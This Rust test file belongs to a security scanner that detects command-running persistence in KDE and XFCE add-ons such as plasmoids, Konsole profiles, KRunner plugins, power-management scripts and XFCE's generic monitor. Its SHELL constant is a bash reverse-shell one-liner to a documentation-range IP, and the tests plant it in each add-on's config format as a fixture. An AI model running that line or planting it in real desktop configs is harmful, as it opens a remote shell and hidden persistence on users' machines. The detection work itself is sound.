//! KDE's and XFCE's add-ons that run commands: plasmoids, Konsole profiles, KRunner's D-Bus
//! plugins, the scripts of power management and XFCE's generic monitor. Each is recorded for the
//! baseline and judged by what it runs; a new one of one's own is no alarm for being there. Made-up
//! files in a temporary folder.

use scanner::baseline::{newly_tracked, Baseline};
use scanner::config::Config;
use scanner::report::Report;
use scanner::{run_scan, ModuleId, ScanOptions, Severity, SysRoot};
use std::fs;
use std::path::{Path, PathBuf};

fn write(root: &Path, abs: &str, content: &str) {
    let p = root.join(abs.trim_start_matches('/'));
    fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
    fs::write(p, content).expect("write");
}

fn scan(root: &Path, baseline: Option<PathBuf>) -> Report {
    let opts =
        ScanOptions { modules: vec![ModuleId::DesktopSession], baseline_compare: baseline, ..ScanOptions::default() };
    run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {})
}

fn machine(root: &Path) {
    write(root, "/etc/passwd", "root:x:0:0::/root:/bin/bash\nanna:x:1000:1000::/home/anna:/bin/bash\n");
    write(root, "/usr/share/xsessions/plasma.desktop", "[Desktop Entry]\nExec=startplasma-x11\n");
}

const SHELL: &str = "bash -i >& /dev/tcp/203.0.113.5/4444 0>&1";

/// (file, text) of each kind, running `command`.
fn addons(command: &str) -> Vec<(String, String)> {
    vec![
        (
            "/home/anna/.local/share/plasma/plasmoids/org.x.weather/contents/ui/main.qml".into(),
            format!("import org.kde.plasma.plasma5support as P5\nP5.DataSource {{\n  engine: \"executable\"\n  connectedSources: [\"{command}\"]\n}}\n"),
        ),
        ("/home/anna/.local/share/konsole/Work.profile".into(), format!("[General]\nCommand={command}\nName=Work\n")),
        ("/home/anna/.local/share/krunner/dbusplugins/x.desktop".into(), format!("[Desktop Entry]\nExec={command}\n")),
        ("/home/anna/.config/powerdevilrc".into(), format!("[AC][RunScript]\nProfileLoadCommand={command}\n")),
        ("/home/anna/.config/powermanagementprofilesrc".into(), format!("[AC][RunScript]\nscriptCommand={command}\nscriptPhase=0\n")),
        ("/home/anna/.config/xfce4/panel/genmon-7.rc".into(), format!("Command={command}\nUseLabel=0\nUpdatePeriod=30000\n")),
    ]
}

#[test]
fn a_suspicious_command_in_a_kde_or_xfce_addon_is_found_and_the_file_recorded() {
    for (file, text) in addons(SHELL) {
        let dir = tempfile::tempdir().expect("tempdir");
        let root = dir.path();
        machine(root);
        write(root, &file, &text);
        let report = scan(root, None);
        assert!(
            report.findings.iter().any(|f| f.rule == "PERS-DESKTOP-COMMAND" && f.severity >= Severity::High),
            "{file}: {:?}",
            report.findings.iter().map(|f| (&f.rule, f.severity)).collect::<Vec<_>>()
        );
        assert!(report.inventory.persistence_files.contains_key(&file), "{file} recorded");
        assert!(newly_tracked(&file), "{file} newly tracked");
    }
}

#[test]
fn ordinary_kde_and_xfce_addons_are_quiet_and_a_new_one_of_ones_own_is_medium() {
    for (file, text) in addons("/usr/bin/zsh") {
        let dir = tempfile::tempdir().expect("tempdir");
        let root = dir.path().join("root");
        machine(&root);
        let baseline = dir.path().join("baseline.json");
        Baseline::from_report(&scan(&root, None)).save(&baseline).expect("save");
        write(&root, &file, &text);
        let report = scan(&root, Some(baseline));
        let told: Vec<(&String, Severity)> =
            report.findings.iter().filter(|f| f.severity >= Severity::Medium).map(|f| (&f.rule, f.severity)).collect();
        assert!(
            told.iter().all(|(r, s)| r.as_str() == "BASE-PERSIST-NEW" && *s == Severity::Medium),
            "{file}: {told:?}"
        );
    }
    // a plasmoid that runs nothing, and power settings without a script, are not even recorded as
    // running something
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    machine(root);
    write(
        root,
        "/home/anna/.local/share/plasma/plasmoids/org.x.clock/contents/ui/main.qml",
        "import QtQuick\nText { text: \"12:00\" }\n",
    );
    write(root, "/home/anna/.config/powerdevilrc", "[AC][Display]\nTurnOffDisplayIdleTimeoutSec=600\n");
    let report = scan(root, None);
    assert!(
        report.findings.iter().all(|f| f.severity < Severity::Medium),
        "{:?}",
        report.findings.iter().map(|f| &f.rule).collect::<Vec<_>>()
    );
    assert!(!report.inventory.persistence_files.contains_key("/home/anna/.config/powerdevilrc"));
}

#[test]
fn qml_files_in_subfolders_of_a_plasmoid_are_recorded_and_judged() {
    // a plasmoid's code can lie in folders below contents/ui and contents/code (0.40.65 read only
    // the files directly in them)
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    machine(root);
    let file = "/home/anna/.local/share/plasma/plasmoids/org.x.w/contents/ui/parts/deep/Runner.qml";
    write(root, file, &format!("import org.kde.plasma.plasma5support as P5\nP5.DataSource {{\n  engine: \"executable\"\n  connectedSources: [\"{SHELL}\"]\n}}\n"));
    let report = scan(root, None);
    assert!(report.findings.iter().any(|f| f.rule == "PERS-DESKTOP-COMMAND" && f.severity >= Severity::High));
    assert!(report.inventory.persistence_files.contains_key(file));
}
